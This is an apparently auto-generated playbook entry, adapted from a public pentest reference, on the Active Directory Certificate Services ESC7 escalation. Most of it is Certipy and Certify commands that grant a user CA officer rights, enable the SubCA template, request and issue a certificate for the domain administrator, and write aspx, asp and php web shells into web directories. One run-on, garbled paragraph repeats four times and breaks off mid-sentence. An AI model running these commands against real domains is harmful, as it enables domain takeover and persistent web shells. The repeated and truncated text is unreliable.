# Active Directory - Certificate ESC7

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ABA30FCC24114B60`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/ad-adcs-esc07.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adcs-esc07.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Exploitation Detect CAs that allow low privileged users the ManageCA or Manage Certificates permissions Certify.exe find /vulnerable or certipy find -enabled -u user@domain.local -p password -dc-ip {target_ip} add "Manage Certificates" privilege certipy ca -ca 'DOMAIN-CA' -username user@domain.local -p GoldCrown -add-officer user -dc-ip {target_ip} -target-ip {target_ip} Change the CA settings to enable the SAN extension for all the templates under the vulnerable CA (ESC6) Certify.exe setconfig /enablesan /restart Request the certificate with the desired SAN. Certify.exe request /template:User /altname:super.adm Grant approval if required or disable the approval requirement Grant Certify.exe

## Concept

Exploitation Detect CAs that allow low privileged users the ManageCA or Manage Certificates permissions Certify.exe find /vulnerable or certipy find -enabled -u user@domain.local -p password -dc-ip {target_ip} add "Manage Certificates" privilege certipy ca -ca 'DOMAIN-CA' -username user@domain.local -p GoldCrown -add-officer user -dc-ip {target_ip} -target-ip {target_ip} Change the CA settings to enable the SAN extension for all the templates under the vulnerable CA (ESC6) Certify.exe setconfig /enablesan /restart Request the certificate with the desired SAN. Certify.exe request /template:User /altname:super.adm Grant approval if required or disable the approval requirement Grant Certify.exe

## Objective

Reproduce the documented solution for Active Directory - Certificate ESC7 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ESC7 - Vulnerable Certificate Authority Access Control
- ESC7 - Vulnerable Certificate Authority Access Control (command 2)

## Phases

### analysis: ESC7 - Vulnerable Certificate Authority Access Control

Exploitation Detect CAs that allow low privileged users the ManageCA or Manage Certificates permissions Certify.exe find /vulnerable or certipy find -enabled -u user@domain.local -p password -dc-ip {target_ip} add "Manage Certificates" privilege certipy ca -ca 'DOMAIN-CA' -username user@domain.local -p GoldCrown -add-officer user -dc-ip {target_ip} -target-ip {target_ip} Change the CA settings to enable the SAN extension for all the templates under the vulnerable CA (ESC6) Certify.exe setconfig

```bash
# Get the current CDP list. Useful to find remote writable shares:
Certify.exe writefile /ca:SERVER\ca-name /readonly

# Write an aspx shell to a local web directory:
Certify.exe writefile /ca:SERVER\ca-name /path:C:\Windows\SystemData\CES\CA-Name\shell.aspx /input:C:\Local\Path\shell.aspx

# Write the default asp shell to a local web directory:
Certify.exe writefile /ca:SERVER\ca-name /path:c:\inetpub\wwwroot\shell.asp

# Write a php shell to a remote web directory:
Certify.exe writefile /ca:SERVER\ca-name /path:\\remote.server\share\shell.php /input:C:\Local\path\shell.php
```

### analysis: ESC7 - Vulnerable Certificate Authority Access Control (command 2)

Exploitation Detect CAs that allow low privileged users the ManageCA or Manage Certificates permissions Certify.exe find /vulnerable or certipy find -enabled -u user@domain.local -p password -dc-ip {target_ip} add "Manage Certificates" privilege certipy ca -ca 'DOMAIN-CA' -username user@domain.local -p GoldCrown -add-officer user -dc-ip {target_ip} -target-ip {target_ip} Change the CA settings to enable the SAN extension for all the templates under the vulnerable CA (ESC6) Certify.exe setconfig

```bash
# enable SubCA template
certipy ca -ca 'DOMAIN-CA' -enable-template 'SubCA' -username user@domain.local -p password -dc-ip {target_ip} -target-ip {target_ip}

# request a certificate based on subCA template
certipy req -ca 'DOMAIN-CA' -username user@domain.local -p password -dc-ip {target_ip} -target-ip {target_ip} -template SubCA -upn administrator@domain.local

# issue failed certificate request
certipy ca -ca 'DOMAIN-CA' -issue-request 7 -username user@domain.local -p password -dc-ip {target_ip} -target-ip {target_ip}

# retrieve the issued certificate
certipy req -ca 'DOMAIN-CA' -username user@domain.local -p password -dc-ip {target_ip} -target-ip {target_ip} -retrieve 7
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/ad-adcs-esc07.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/ad-adcs-esc07.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
